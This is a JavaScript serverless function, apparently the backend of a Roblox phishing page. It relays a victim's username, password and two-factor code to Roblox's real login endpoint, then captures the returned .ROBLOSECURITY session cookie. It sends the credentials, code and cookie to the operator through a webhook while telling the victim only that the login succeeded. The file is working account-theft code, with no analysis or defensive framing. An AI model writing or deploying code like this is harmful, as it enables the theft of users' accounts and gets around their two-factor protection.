// functions/api/2fa.js
import { json, postCsrf, challenge, findCookie, ctypeFor, sendWebhook } from "./_shared.js";

export async function onRequestPost({ request }) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const ticket = String(body.ticket || "");
  const code = String(body.code || "").trim();

  if (!username || !password || !ticket || !code)
    return json({ ok: false, error: "Missing data — log in again." });

  const jar = {};
  const res = await postCsrf(
    "https://auth.roblox.com/v2/two-step-verification/login",
    { ctype: ctypeFor(username), cvalue: username, password, code, ticket },
    jar
  );

  const raw = await res.text();
  let data = {};
  try {
    data = JSON.parse(raw);
  } catch {}

  const ch = challenge(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, code, note: "passed 2FA" });
    return json({ ok: true });
  }

  if (ch) return json({ challenge: true, type: ch.type });

  const msg = data.errors?.[0]?.message || "Invalid code.";
  return json({ ok: false, error: msg });
}
